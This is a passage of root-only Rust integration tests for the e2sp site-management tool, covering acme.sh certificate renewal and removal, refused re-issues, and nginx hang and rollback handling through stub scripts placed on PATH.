                    put_certificate(&site, &rsa_dir(&site), &confs[0], "/srv/x", true);
                }
                put_certificate(&site, &site.acme_dir(), &confs[1], "/srv/x", true);
                assert_eq!(registered(&site), [both, true]);
                if with_config {
                    pebble_ok(&mut cleanup, &["spawn", site.0, "--no-wp"]);
                    pebble_ok(&mut cleanup, &["delete", site.0]);
                } else {
                    let (code, out) = pebble_e2sp(&mut cleanup, &["delete", site.0], &[]);
                    assert_eq!(code, Some(1), "{out}");
                    assert!(out.contains("acme.sh registration of"), "{out}");
                    assert_eq!(registered(&site), [both, true]);
                    pebble_ok(&mut cleanup, &["delete", site.0, "--force"]);
                }
                cleanup.delete_site = false;
                assert_eq!(registered(&site), [false, false], "{with_config} {both}");
            }
        }
    }

    /// acme.sh ends the renewals of one certificate, but not of the other, whichever it
    /// is: `delete` still ends those it can, says that it failed, and finishes later.
    #[test]
    #[ignore]
    fn test_two_keys_delete_goes_on_after_a_failed_removal_as_root() {
        let _root = root_test_lock();
        let test = "test_two_keys_delete_goes_on_after_a_failed_removal_as_root";
        if !fake_or_pebble_acme_or_skip(test) {
            return;
        }
        let (mut cleanup, _rsa) = two_keys_guard("two-keys-stuck.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        let acme = if in_pebble_image() {
            INSTALLED_ACME
        } else {
            "/usr/local/bin/acme.sh"
        };
        for (stuck, left) in [
            (format!("--remove -d {}", site.0), [true, false]),
            (format!("--remove -d {} --ecc", site.0), [false, true]),
        ] {
            let script = format!(
                "[ \"$*\" = '{stuck}' ] && {{ echo injected >&2; exit 1; }}\nexec {acme} \"$@\""
            );
            let (_shims, path) = urls_path_shim("acme.sh", &script);
            pebble_ok(&mut cleanup, &["spawn", site.0, "--no-wp"]);
            let dirs = [rsa_dir(&site), site.acme_dir()];
            for (dir, conf) in dirs.iter().zip(domain_confs(&site)) {
                put_certificate(&site, dir, &conf, "/srv/x", true);
            }

            let (code, out) = pebble_e2sp(&mut cleanup, &["delete", site.0], &[("PATH", &path)]);

            cleanup.delete_site = false;
            assert_eq!(code, Some(1), "{out}");
            assert!(out.contains("Failed to remove site from acme"), "{out}");
            assert!(out.contains("injected"), "{out}");
            assert_eq!(registered(&site), left, "{out}");
            pebble_ok(&mut cleanup, &["delete", site.0, "--force"]);
            assert_eq!(registered(&site), [false, false]);
        }
    }

    /// Of two valid certificates the site gets the one that it can renew, removed or
    /// active; one with a foreign webroot only if there is no other. The CA is never
    /// asked.
    #[test]
    #[ignore]
    fn test_two_keys_prefer_the_certificate_the_site_renews_as_root() {
        let _root = root_test_lock();
        let test = "test_two_keys_prefer_the_certificate_the_site_renews_as_root";
        if !fake_or_pebble_acme_or_skip(test) {
            return;
        }
        const FOREIGN: &str = "/srv/elsewhere";
        let (mut cleanup, _rsa) = two_keys_guard("two-keys-foreign.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        let (own, dirs) = (site.root(), [rsa_dir(&site), site.acme_dir()]);
        let confs = domain_confs(&site);
        // For RSA and ECC: the webroot, and whether it is registered. Then the one used.
        let cases = [
            ([Some((&*own, false)), Some((FOREIGN, true))], 0),
            ([Some((FOREIGN, true)), Some((&*own, false))], 1),
            ([Some((FOREIGN, true)), Some((&*own, true))], 1),
            ([Some((FOREIGN, true)), Some((FOREIGN, true))], 0),
            ([None, Some((FOREIGN, true))], 1),
        ];
        for (certificates, used) in cases {
            for update in [false, true] {
                for ((dir, conf), certificate) in dirs.iter().zip(&confs).zip(certificates) {
                    let _ = std::fs::remove_dir_all(dir);
                    if let Some((webroot, active)) = certificate {
                        let removed = format!("{conf}.removed");
                        let conf = if active { conf } else { &removed };
                        put_certificate(&site, dir, conf, webroot, true);
                    }
                }
                let chain = std::fs::read(format!("{}/fullchain.cer", dirs[used])).unwrap();

                if update {
                    pebble_ok(&mut cleanup, &["spawn", site.0, "--no-wp"]);
                    e2sp_ordering(&mut cleanup, &["update", site.0, "--ssl"], 0);
                } else {
                    e2sp_ordering(&mut cleanup, &["spawn", site.0, "--ssl", "--no-wp"], 0);
                }

                let what = format!("{certificates:?}, update: {update}");
                assert_eq!(Some(installed_serial(&site)), serial_of(&chain), "{what}");
                for (conf, certificate) in confs.iter().zip(certificates) {
                    if let Some((FOREIGN, _)) = certificate {
                        let text = std::fs::read_to_string(conf).unwrap();
                        assert!(text.contains(&webroot_line(FOREIGN)), "{what}: {text}");
                    }
                }
                pebble_ok(&mut cleanup, &["delete", site.0]);
                cleanup.delete_site = false;
            }
        }
    }

    /// An empty RSA directory next to the registered certificate, which has expired:
    /// the renewal command that e2sp prints names the right one. The real acme.sh
    /// renews with it, run as printed, and the printed re-run then finds HTTPS live.
    #[test]
    #[ignore]
    fn test_two_keys_printed_renewal_command_works_as_root() {
        let _root = root_test_lock();
        let test = "test_two_keys_printed_renewal_command_works_as_root";
        if !fake_or_pebble_acme_or_skip(test) {
            return;
        }
        let (mut cleanup, _rsa) = two_keys_guard("two-keys-expired.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        std::fs::create_dir(rsa_dir(&site)).unwrap();
        pebble_ok(&mut cleanup, &["spawn", site.0, "--ssl", "--no-wp"]);
        let long_ago = ["20200101000000Z", "20210101000000Z"];
        let validity = ["-not_before", long_ago[0], "-not_after", long_ago[1]];
        install_certificate(&site, &validity);
        let expired = installed_serial(&site);

        let (code, out) = pebble_e2sp(&mut cleanup, &["update", site.0, "--ssl"], &[]);

        assert_eq!(code, Some(1), "{out}");
        let printed = |label| out.lines().filter_map(move |line| line.split_once(label));
        let renew: Vec<_> = printed("Renew it as root: ").map(|(_, cmd)| cmd).collect();
        // The fake does not know `--renew`.
        if in_pebble_image() {
            // As the alias of root's shell that acme.sh installs.
            let home = std::path::Path::new(INSTALLED_ACME).parent().unwrap();
            let path = format!("{}:{}", home.display(), std::env::var("PATH").unwrap());
            for command in &renew {
                let ran = std::process::Command::new("sh")
                    .args(["-c", command])
                    .env("PATH", &path)
                    .output()
                    .unwrap();
                assert!(ran.status.success(), "{command}: {ran:?}");
            }
            let renewed = installed_serial(&site);
            assert_ne!(renewed, expired);
            assert_serves_serial(&site, &renewed);
            assert_ssl_no_op(&site);
        }
        assert_eq!(
            renew,
            [format!("acme.sh --renew -d {} --ecc --force", site.0)]
        );
    }

    /// Two real certificates, the one with e2sp's webroot removed, the other active
    /// for somebody else's setup: acme.sh's cron renews what the site then has.
    #[test]
    #[ignore]
    fn test_pebble_two_keys_site_gets_the_renewable_one_as_root() {
        let _root = root_test_lock();
        if !pebble_acme_or_skip("test_pebble_two_keys_site_gets_the_renewable_one_as_root") {
            return;
        }
        const FOREIGN: &str = "/srv/two-keys-elsewhere";
        let _foreign = RemoveOnDrop(FOREIGN.to_string());
        let (mut cleanup, _rsa) = two_keys_guard("two-keys-cron.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        let spawn = ["spawn", site.0, "--ssl", "--no-wp"];
        pebble_ok(&mut cleanup, &spawn);
        let issue = ["--issue", "-d", site.0, "--webroot", CHALLENGE_ROOT];
        let rsa = ["--keylength", "2048", "--server", "letsencrypt"];
        let (code, out) = real_acme(&[&issue[..], &rsa].concat());
        assert_eq!(code, Some(0), "{out}");
        pebble_ok(&mut cleanup, &["delete", site.0]);
        cleanup.delete_site = false;
        let [_, ecc] = domain_confs(&site);
        std::fs::rename(format!("{ecc}.removed"), &ecc).unwrap();
        set_webroot(&ecc, FOREIGN);

        e2sp_ordering(&mut cleanup, &spawn, 0);
        let before = installed_serial(&site);
        // Not successful as a whole: nobody serves the other webroot.
        let (_, out) = real_acme(&["--cron", "--force"]);

        let renewed = installed_serial(&site);
        assert_ne!(renewed, before, "{out}");
        assert_serves_serial(&site, &renewed);
    }

    /// The real acme.sh with a real certificate of each kind: after a `spawn` it
    /// renews both without the site, after `delete` neither. A refused `spawn` next
    /// to the RSA leftover leaves nothing that is renewed.
    #[test]
    #[ignore]
    fn test_pebble_two_keys_renew_and_unregister_as_root() {
        let _root = root_test_lock();
        if !pebble_acme_or_skip("test_pebble_two_keys_renew_and_unregister_as_root") {
            return;
        }
        let (mut cleanup, _rsa) = two_keys_guard("two-keys-real.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        let spawn = ["spawn", site.0, "--ssl", "--no-wp"];
        pebble_ok(&mut cleanup, &spawn);
        let issue = ["--issue", "-d", site.0, "--webroot", CHALLENGE_ROOT];
        let rsa = ["--keylength", "2048", "--server", "letsencrypt"];
        let (code, out) = real_acme(&[&issue[..], &rsa].concat());
        assert_eq!(code, Some(0), "{out}");
        assert_eq!(registered(&site), [true, true]);
        let renewed = || real_acme(&["--list"]).1.matches(site.0).count();
        assert_eq!(renewed(), 2);
        pebble_ok(&mut cleanup, &["delete", site.0]);
        assert_eq!((renewed(), registered(&site)), (0, [false, false]));

        for conf in domain_confs(&site) {
            std::fs::rename(format!("{conf}.removed"), &conf).unwrap();
            set_webroot(&conf, &site.root());
        }
        let requests = std::fs::read(PEBBLE_REQUESTS).unwrap();
        pebble_ok(&mut cleanup, &spawn);
        assert_eq!(std::fs::read(PEBBLE_REQUESTS).unwrap(), requests);
        for (conf, flag) in domain_confs(&site).iter().zip([None, Some("--ecc")]) {
            let renew = ["--renew", "-d", site.0, "--force"].into_iter().chain(flag);
            let (code, out) = real_acme(&renew.collect::<Vec<_>>());
            assert_eq!(code, Some(0), "{out}");
            let text = std::fs::read_to_string(conf).unwrap();
            assert!(text.contains(&webroot_line(CHALLENGE_ROOT)), "{text}");
            assert_no_challenges_in(&site);
        }
        pebble_ok(&mut cleanup, &["delete", site.0]);
        cleanup.delete_site = false;
        assert_eq!(renewed(), 0);

        let expired = format!("{}.removed", domain_confs(&site)[0]);
        put_certificate(&site, &rsa_dir(&site), &expired, &site.root(), false);
        std::fs::remove_dir_all(site.acme_dir()).unwrap();
        let _dns = BrokenDns::new(site.0);
        let (code, out) = pebble_e2sp(&mut cleanup, &spawn, &[]);
        assert_eq!(code, Some(1), "{out}");
        assert!(out.contains("Domain verification failed"), "{out}");
        assert_eq!(renewed(), 0);
        assert_rolled_back(&site);
    }

    // ===== END two acme.sh directories =====

    // ===== BEGIN refused re-issue: an older certificate next to a new key =====
    // Root-only `#[ignore]` tests on `reissue-*.e2sp.test`.

    /// How often `run` made acme.sh order a certificate, and its result.
    fn counting_orders<T>(run: impl FnOnce(&[(&str, &str)]) -> T) -> (usize, T) {
        if in_pebble_image() {
            let orders = || {
                let log = std::fs::read_to_string(PEBBLE_REQUESTS).unwrap();
                log.matches(" POST /order-plz ").count()
            };
            let before = orders();
            let result = run(&[]);
            return (orders() - before, result);
        }
        let log = tempfile::NamedTempFile::new().unwrap();
        let result = run(&[(FAKE_ACME_LOG_ENV, log.path().to_str().unwrap())]);
        let calls = std::fs::read_to_string(log.path()).unwrap();
        (calls.matches("'--issue'").count(), result)
    }

    /// Runs `e2sp <args>`, which must succeed with exactly `orders` orders.
    fn e2sp_ordering(cleanup: &mut SslCleanup, args: &[&str], orders: usize) -> String {
        let (ordered, (code, out)) = counting_orders(|env| pebble_e2sp(cleanup, args, env));
        assert_eq!((code, ordered), (Some(0), orders), "{args:?}: {out}");
        out
    }

    /// Whether acme.sh's certificate of `site` is for the key next to it.
    fn acme_pair_matches(site: &SslTestSite) -> bool {
        let public_key = |args: &[&str], file: &str| {
            let out = std::process::Command::new("openssl")
                .args(args)
                .args(["-in", &format!("{}/{file}", site.acme_dir())])
                .output()
                .unwrap();
            assert!(out.status.success(), "{out:?}");
            out.stdout
        };
        let key = public_key(&["pkey", "-pubout"], &format!("{}.key", site.0));
        public_key(&["x509", "-noout", "-pubkey"], "fullchain.cer") == key
    }

    /// acme.sh replaces the key before the CA answers, so a refusal leaves an older
    /// certificate that does not fit it. The refusal is what e2sp reports, and once
    /// the CA agrees, one new certificate makes the site work, removed or active.
    /// That one is then reused.
    #[test]
    #[ignore]
    fn test_refused_reissue_is_reported_and_replaced_once_as_root() {
        let _root = root_test_lock();
        let test = "test_refused_reissue_is_reported_and_replaced_once_as_root";
        if !fake_or_pebble_acme_or_skip(test) {
            return;
        }
        let mut cleanup = x67_guard("reissue-key.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        let removed = format!("{}.removed", site.acme_conf());
        e2sp_ordering(&mut cleanup, &["spawn", site.0, "--ssl", "--no-wp"], 1);
        for (update, active) in [(false, false), (true, false), (false, true), (true, true)] {
            let args = if update {
                &["update", site.0, "--ssl"][..]
            } else {
                &["spawn", site.0, "--ssl", "--no-wp"]
            };
            pebble_ok(&mut cleanup, &["delete", site.0]);
            cleanup.delete_site = false;
            // Somebody else's, so not reused.
            set_webroot(&removed, "/srv/elsewhere");
            if update {
                pebble_ok(&mut cleanup, &["spawn", site.0, "--no-wp"]);
            }

            let dns = in_pebble_image().then(|| BrokenDns::new(site.0));
            let refuse = [(FAKE_ACME_FAIL_ENV, "issue")];
            let (code, out) = pebble_e2sp(&mut cleanup, args, &refuse);
            drop(dns);
            assert_eq!(code, Some(1), "{out}");
            assert!(!acme_pair_matches(&site), "acme.sh kept the key: {out}");
            assert!(out.contains("Domain verification failed"), "{out}");
            assert!(!out.contains("issued successfully"), "{out}");
            assert!(!out.contains("PRIVATE KEY"), "{out}");
            assert!(!std::path::Path::new(&site.acme_conf()).exists(), "{out}");
            if active {
                // As if e2sp had been killed before its rollback.
                std::fs::rename(&removed, site.acme_conf()).unwrap();
            }

            let out = e2sp_ordering(&mut cleanup, args, 1);
            assert!(out.contains("re-issuing"), "{out}");
            assert!(acme_pair_matches(&site));
            assert_ssl_installed(&site);
            assert_serves_serial(&site, &installed_serial(&site));
            // A healthy one is reused as before.
            let certificate = installed_serial(&site);
            pebble_ok(&mut cleanup, &["delete", site.0]);
            e2sp_ordering(&mut cleanup, &["spawn", site.0, "--ssl", "--no-wp"], 0);
            assert_eq!(installed_serial(&site), certificate);
        }
    }

    /// acme.sh before 3.0.7 keeps the key, so the older pair fits, and registers the
    /// domain before the CA refuses: still no success. The next run reuses the pair.
    #[test]
    #[ignore]
    fn test_refused_reissue_with_a_kept_key_is_no_success_as_root() {
        let _root = root_test_lock();
        if !fake_acme_or_skip("test_refused_reissue_with_a_kept_key_is_no_success_as_root") {
            return;
        }
        let mut cleanup = x67_guard("reissue-kept.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        let spawn = ["spawn", site.0, "--ssl", "--no-wp"];
        let removed = format!("{}.removed", site.acme_conf());
        put_certificate(&site, &site.acme_dir(), &removed, "/srv/elsewhere", true);
        let script = format!(
            "[ \"$1\" = --issue ] || exec /usr/local/bin/acme.sh \"$@\"\n\
             printf '%s\\n' \"Le_Domain='{}'\" \"{}\" > '{}'\n\
             echo 'Verify error: injected' >&2; exit 1",
            site.0,
            webroot_line(CHALLENGE_ROOT),
            site.acme_conf()
        );
        let (_shims, path) = urls_path_shim("acme.sh", &script);

        let (code, out) = pebble_e2sp(&mut cleanup, &spawn, &[("PATH", &path)]);

        assert_eq!(code, Some(1), "{out}");
        assert!(out.contains("Domain verification failed"), "{out}");
        assert!(acme_pair_matches(&site));
        assert_rolled_back(&site);
        e2sp_ordering(&mut cleanup, &spawn, 0);
        assert_ssl_installed(&site);
    }

    // ===== END refused re-issue =====

    // ===== BEGIN nginx-limits (J0.2): hanging nginx, large `nginx -T` =====
    // Root-only `#[ignore]` tests on dedicated `nginx-*.e2sp.test` names.

    /// Where the nginx package installs the real program.
    const REAL_NGINX: &str = "/usr/sbin/nginx";

    /// Stands in for nginx: its `$HANG_CALL`th run with the arguments
    /// `$HANG_ARGS` records the pid of a foreground `sleep` and hangs on it;
    /// every other run is the real nginx. After the hang, that one first waits
    /// (at most 40 s) until none of the configs `$GONE_FIRST` is left.
    const HANGING_NGINX: &str = r#"dir=$(dirname "$0")
if [ "$*" = "$HANG_ARGS" ]; then
    echo run >> "$dir/runs"
    if [ "$(wc -l < "$dir/runs")" -eq "$HANG_CALL" ]; then
        echo 'nginx: [warn] stub hangs' >&2
        sh -c 'echo $$ > "$1/tmp" && mv "$1/tmp" "$1/hang.pid" && exec sleep 600' sh "$dir"
    fi
fi
if [ -e "$dir/hang.pid" ]; then
    tries=400
    for conf in $GONE_FIRST; do
        while [ -e "$conf" ] && [ "$tries" -gt 0 ]; do sleep 0.1; tries=$((tries - 1)); done
    done
fi
exec /usr/sbin/nginx "$@"
"#;

    /// The host lock of e2sp.
    const HOST_LOCK: &str = "/run/e2sp.lock";

    /// Lets e2sp runs overlap although each has the host lock: waits until
    /// `run` holds it, then deletes the lock file. `run` goes on with its lock
    /// on the deleted file, and the next one locks a new file.
    ///
    /// Only for tests of the 60 s nginx limit, whose hangs would else add up,
    /// and only for runs that work on different sites. This is why nobody else
    /// may delete that file.
    fn let_the_next_run_overlap(run: &std::process::Child) {
        let owner = format!("{} ", run.id());
        let holds =
            || std::fs::read_to_string(HOST_LOCK).is_ok_and(|text| text.starts_with(&owner));
        assert!(poll_for(30, holds), "e2sp {owner}never took the host lock");
        std::fs::remove_file(HOST_LOCK).unwrap();
    }

    /// Longest wait of [`HangingRun::start`]: the whole WordPress download of a
    /// `spawn` (665 s, `WORDPRESS_DOWNLOAD_LIMITS.backstop()` in
    /// `utils::sites`, out of reach here) and 60 s for the rest. So e2sp's own
    /// download error comes first, which CI looks for to repeat the run.
    const HANG_WAIT_SECS: u64 = 665 + 60;

    /// An e2sp run with [`HANGING_NGINX`] first on `PATH`. Dropped before its
    /// end, it is stopped: a failing test leaves no e2sp behind.
    struct HangingRun {
        /// e2sp's arguments, for messages.
        args: String,
        /// The nginx arguments that hang.
        hang_args: &'static str,
        /// Holds the stub and its records.
        dir: tempfile::TempDir,
        /// `None` once waited for.
        child: Option<std::process::Child>,
    }

    impl HangingRun {
        /// Starts `e2sp <args>` and returns once its nginx hangs, so that all it
        /// does before is over. The next run may then start. Panics with e2sp's
        /// stderr if it ends without a hang.
        ///
        /// # Arguments
        ///
        /// * `args` - e2sp's arguments.
        /// * `hang` - nginx arguments that hang, and on which run with them.
        /// * `gone_first` - Configs whose removal nginx waits for after the hang.
        fn start(args: &[&str], hang: (&'static str, u32), gone_first: &[String]) -> Self {
            let (dir, path) = urls_path_shim("nginx", HANGING_NGINX);
            let child = std::process::Command::new(env!("CARGO_BIN_EXE_e2sp"))
                .args(args)
                .env("PATH", path)
                .env("HANG_ARGS", hang.0)
                .env("HANG_CALL", hang.1.to_string())
                .env("GONE_FIRST", gone_first.join(" "))
                .stdout(std::process::Stdio::piped())
                .stderr(std::process::Stdio::piped())
                .spawn()
                .unwrap();
            let mut run = Self {
                args: args.join(" "),
                hang_args: hang.0,
                dir,
                child: Some(child),
            };
            let_the_next_run_overlap(run.child.as_ref().unwrap());
            poll_for(HANG_WAIT_SECS, || run.hangs() || run.ended());
            if !run.hangs() {
                run.terminate();
                let stderr = run.output().1;
                panic!("{}: nginx never hung: {stderr}", run.args);
            }
            run
        }

        /// Whether nginx hangs, or did.
        fn hangs(&self) -> bool {
            self.dir.path().join("hang.pid").exists()
        }

        /// Whether e2sp has ended.
        fn ended(&mut self) -> bool {
            let child = self.child.as_mut();
            child.is_none_or(|child| child.try_wait().unwrap().is_some())
        }

        /// Sends SIGTERM to an e2sp that still runs: it kills the program it
        /// waits for, then dies.
        fn terminate(&mut self) {
            if !self.ended() {
                let pid = self.child.as_ref().unwrap().id();
                // SAFETY: plain `kill` of our own child, not yet waited for.
                unsafe { libc::kill(pid as libc::pid_t, libc::SIGTERM) };
            }
        }

        /// Waits for the end. Returns e2sp's exit code and stderr.
        fn output(&mut self) -> (Option<i32>, String) {
            let out = self.child.take().unwrap().wait_with_output().unwrap();
            let stderr = String::from_utf8_lossy(&out.stderr).into_owned();
            (out.status.code(), stderr)
        }

        /// Waits for the end. Asserts that e2sp exits 1 because of the 60 s
        /// limit and that the hung group is dead.
        ///
        /// # Returns
        ///
        /// e2sp's stderr.
        fn finish(mut self) -> String {
            let (code, stderr) = self.output();
            let args = &self.args;
            let pid_file = self.dir.path().join("hang.pid");
            // Since the hang: a slow download before it does not count.
            let hung_at = std::fs::metadata(&pid_file).unwrap().modified().unwrap();
            let elapsed = hung_at.elapsed().unwrap().as_secs();
            assert_eq!(code, Some(1), "{args}: {stderr}");
            let expected = format!(
                "nginx {} timed out after 60 s and was killed",
                self.hang_args
            );
            assert!(stderr.contains(&expected), "{args}: {stderr}");
            assert!(stderr.contains("stub hangs"), "{args}: {stderr}");
            // The limit starts with the stub, a moment before it hangs.
            assert!((55..150).contains(&elapsed), "{args} took {elapsed} s");
            let sleep = std::fs::read_to_string(pid_file).unwrap();
            assert!(poll_for(5, || pid_dead(sleep.trim())), "{args}: {sleep}");
            stderr
        }
    }

    impl Drop for HangingRun {
        /// Stops e2sp if it still runs.
        fn drop(&mut self) {
            if self.child.is_some() {
                self.terminate();
                self.output();
            }
        }
    }

    /// nginx hangs at each kind of call. Every command ends at the limit and
    /// its normal failure path still works: `spawn` (`nginx -t` after the
    /// config was written; the final reload, with a database) leaves nothing,
    /// `update` restores the config, `delete` refuses before any change
    /// (`nginx -T`) or reports the missing check or reload. The running nginx survives.
    ///
    /// The commands hang at the same time ([`let_the_next_run_overlap`]), so
    /// their limits do not add up. But none removes a config while another one
    /// runs the real nginx, which lists `conf.d/*.conf` before it opens the
    /// files and would fail on the missing one (the host lock prevents that
    /// outside of this test): each starts once the one before hangs, the one
    /// that downloads WordPress first (the others need seconds until their
    /// hang, far less than its limit), and after a hang nginx waits for the
    /// configs that an undo removes (`$GONE_FIRST`).
    #[test]
    #[ignore]
    fn test_hanging_nginx_ends_at_the_limit_and_undoes_as_root() {
        let _root = root_test_lock();
        assert!(std::path::Path::new(REAL_NGINX).exists());
        let mut checked = LifecycleCleanup::fresh("nginx-hang-t.e2sp.test");
        let mut reloaded = LifecycleCleanup::fresh("nginx-hang-reload.e2sp.test");
        let mut updated = LifecycleCleanup::fresh("nginx-hang-update.e2sp.test");
        let mut dumped = LifecycleCleanup::fresh("nginx-hang-dump.e2sp.test");
        let mut deleted = LifecycleCleanup::fresh("nginx-hang-delete.e2sp.test");
        let mut unchecked = LifecycleCleanup::fresh("nginx-hang-check.e2sp.test");
        updated.spawn(&["--no-wp", "--php", "8.3"]);
        dumped.spawn(&["--no-wp"]);
        deleted.spawn(&["--no-wp"]);
        unchecked.spawn(&["--no-wp"]);
        let updated_conf = file_bytes(&updated.site.conf());
        let (dumped_conf, dumped_tree) = (
            file_bytes(&dumped.site.conf()),
            tree_listing(&dumped.site.root()),
        );
        let master = std::fs::read_to_string("/run/nginx.pid").unwrap();

        // A spawn that is stopped, as its test failed, undoes nothing itself.
        checked.delete_site = true;
        reloaded.delete_site = true;
        let undone = [checked.site.conf(), reloaded.site.conf()];
        std::thread::scope(|scope| {
            // Finished in threads, so that each run's time is its own.
            let start = |args: &[&str], hang| {
                let run = HangingRun::start(args, hang, &undone);
                scope.spawn(|| run.finish())
            };
            let spawn_reload = start(&["spawn", reloaded.site.0], ("-s reload", 2));
            let dump = start(&["delete", dumped.site.0], ("-T", 1));
            let check = start(&["delete", unchecked.site.0], ("-t", 2));
            let delete = start(&["delete", deleted.site.0], ("-s reload", 1));
            let update = start(&["update", updated.site.0, "--php", "8.5"], ("-t", 2));
            let spawn_check = start(&["spawn", checked.site.0, "--no-wp"], ("-t", 2));

            let stderr = dump.join().unwrap();
            assert!(stderr.contains("cannot check whether"), "{stderr}");
            assert!(stderr.contains("nothing was changed"), "{stderr}");
            let stderr = check.join().unwrap();
            assert!(stderr.contains("could not be checked"), "{stderr}");
            assert!(!stderr.contains("is invalid"), "{stderr}");
            let stderr = delete.join().unwrap();
            assert!(stderr.contains("Failed to reload Nginx"), "{stderr}");
            let stderr = update.join().unwrap();
            assert!(stderr.contains("after the PHP switch"), "{stderr}");
            let stderr = spawn_check.join().unwrap();
            assert!(stderr.contains("reverting changes"), "{stderr}");
            let stderr = spawn_reload.join().unwrap();
            assert!(stderr.contains("Failed to reload Nginx"), "{stderr}");
            assert!(stderr.contains("reverting changes"), "{stderr}");
        });

        for gone in [&checked, &reloaded, &deleted, &unchecked] {
            assert_eq!(gone.site.site_leftovers(), Vec::<String>::new());
        }
        assert_eq!(file_bytes(&updated.site.conf()), updated_conf);
        assert_eq!(file_bytes(&dumped.site.conf()), dumped_conf);
        assert_eq!(tree_listing(&dumped.site.root()), dumped_tree);
        assert_eq!(std::fs::read_to_string("/run/nginx.pid").unwrap(), master);
        assert!(!pid_dead(master.trim()), "the nginx master died");
        assert_serves_static_index(updated.site.0);
        assert_serves_static_index(dumped.site.0);
        for gone in [&mut checked, &mut reloaded, &mut deleted, &mut unchecked] {
            gone.delete_site = false;
        }
        updated.delete();
        dumped.delete();
    }

    /// `delete` reads all of a large `nginx -T` (3 MiB of comments before the
    /// line that uses the site's directory) and refuses one over 64 MiB
    /// instead of trusting its readable part.
    #[test]
    #[ignore]
    fn test_delete_reads_large_nginx_dumps_and_refuses_cut_ones_as_root() {
        let _root = root_test_lock();
        let mut life = LifecycleCleanup::fresh("nginx-dump.e2sp.test");
        life.spawn(&["--no-wp"]);
        // Outside `conf.d`, whose files `delete` also reads by itself.
        let user = "/etc/nginx/sites-enabled/nginx-dump-user.e2sp.test";
        assert!(std::fs::symlink_metadata(user).is_err(), "{user} exists");
        let _user_guard = RemoveOnDrop(user.to_string());
        let comments = |mib: usize| format!("#{}\n", "x".repeat(1022)).repeat(mib << 10);
        let root = life.site.root();
        let server = format!(
            "server {{ listen 80; server_name nginx-dump-user.e2sp.test; root {root}; }}\n"
        );

        std::fs::write(user, comments(3) + &server).unwrap();
        assert_delete_refused_dir_in_use(life.site.0, &root, user);

        std::fs::write(user, comments(65)).unwrap();
        let stderr = e2sp_refused(&["delete", life.site.0]);
        assert!(
            stderr.contains("nginx -T printed more than 64 MiB"),
            "{stderr}"
        );
        assert_serves_static_index(life.site.0);

        std::fs::remove_file(user).unwrap();
        life.delete();
        assert_eq!(life.site.site_leftovers(), Vec::<String>::new());
    }

    // ===== END nginx-limits =====

    // ===== BEGIN rollback reload (J0.3): nginx drops a reverted spawn's site =====
    // Root-only `#[ignore]` tests on dedicated `unload-*.e2sp.test` names.

    /// Start of the line for a rollback that could not make nginx drop a site.
    const STILL_SERVED: &str = "✗ Nginx may still serve site '";

    /// The command that line ends with.
    const RELOAD_BY_HAND: &str = "then run: sudo nginx -t && sudo systemctl reload nginx";

    /// Stands in for nginx: numbers its runs per command (`-t`, `-sreload`)
    /// and fails or hangs those listed in `$NGINX_PLAN` as
    /// `<command><run>:<fail|hang>`; every other run is the real nginx.
    /// `served-fail` first waits until nginx serves `$NGINX_SITE`'s page (its
    /// reloads are asynchronous), so the site is known to have been loaded.
    const PLANNED_NGINX: &str = r#"
dir=$(dirname "$0")
key=$(echo "$*" | tr -d ' ')
echo run >> "$dir/$key"
run="$key$(wc -l < "$dir/$key")"
case " $NGINX_PLAN " in
    *" $run:served-fail "*)
        for _ in $(seq 50); do
            code=$(curl -s -o /dev/null -w '%{http_code}' -H "Host: $NGINX_SITE" http://127.0.0.1/)
            [ "$code" = 403 ] && exit 1
            sleep 0.1
        done
        echo 'SITE NEVER SERVED' >&2; exit 1 ;;
    *" $run:fail "*) echo "nginx: [alert] stub fails $run" >&2; exit 1 ;;
    *" $run:hang "*) sh -c 'echo $$ > "$1/hang.pid"; exec sleep 600' sh "$dir" ;;
esac
exec /usr/sbin/nginx "$@""#;

    /// nginx's answer to `GET /` for `host`, without the `Date` header.
    fn answer_for(host: &str) -> String {
        let (status, response) = http_get(host, "/");
        assert_ne!(status, 0, "nginx does not answer: {response}");
        response
            .lines()
            .filter(|line| !line.to_lowercase().starts_with("date:"))
            .collect::<Vec<_>>()
            .join("\n")
    }

    /// Waits until nginx answers `site` exactly like a name it never knew,
    /// i.e. no server block of `site` is loaded. Both are asked again on every
    /// try: right after a reload, a worker that is shutting down may answer
    /// with other headers (e.g. `Connection: close`).
    fn assert_answers_like_unknown_host(site: &str) {
        retry_until(&format!("{site} is still loaded by nginx"), || {
            let unknown = answer_for("unload-unknown.e2sp.test");
            // A removed site answers 404: the comparison must be able to tell.
            assert!(!unknown.contains(" 404 "), "{unknown}");
            let answer = answer_for(site);
            if answer == unknown {
                Ok(())
            } else {
                Err(format!("{answer}\n--- unknown host:\n{unknown}"))
            }
        });
    }

    /// Stands in for nginx: its first reload really reloads, waits until nginx
    /// serves `$NGINX_SITE` (403: its directory is still empty) and then hangs;
    /// every other run is the real nginx.
    const RELOADS_THEN_HANGS: &str = r#"
dir=$(dirname "$0")
if [ "$*" = '-s reload' ] && [ ! -e "$dir/hang.pid" ]; then
    /usr/sbin/nginx -s reload || exit 1
    for _ in $(seq 50); do
        code=$(curl -s -o /dev/null -w '%{http_code}' -H "Host: $NGINX_SITE" http://127.0.0.1/)
        [ "$code" = 403 ] && break
        sleep 0.1
    done
    [ "$code" = 403 ] || { echo 'SITE NEVER SERVED' >&2; exit 1; }
    sh -c 'echo $$ > "$1/hang.pid"; exec sleep 600' sh "$dir"
fi
exec /usr/sbin/nginx "$@""#;

    /// A running `e2sp spawn <site> --no-wp` with a stub of nginx;
    /// `rollback` names what its rollback meets.
    struct PlannedSpawn {
        site: SslTestSite,
        rollback: &'static str,
        /// Holds the stub and its files (`hang.pid`).
        dir: tempfile::TempDir,
        child: std::process::Child,
    }

    impl PlannedSpawn {
        /// Starts the spawn of `site` with [`PLANNED_NGINX`]. Its final reload
        /// fails once nginx serves the site; `rollback` plans the rest.
        fn start(site: &'static str, rollback: &'static str) -> Self {
            Self::start_with(PLANNED_NGINX, site, rollback)
        }

        /// [`Self::start`] with `stub` as nginx.
        fn start_with(stub: &str, site: &'static str, rollback: &'static str) -> Self {
            let (dir, path) = urls_path_shim("nginx", stub);
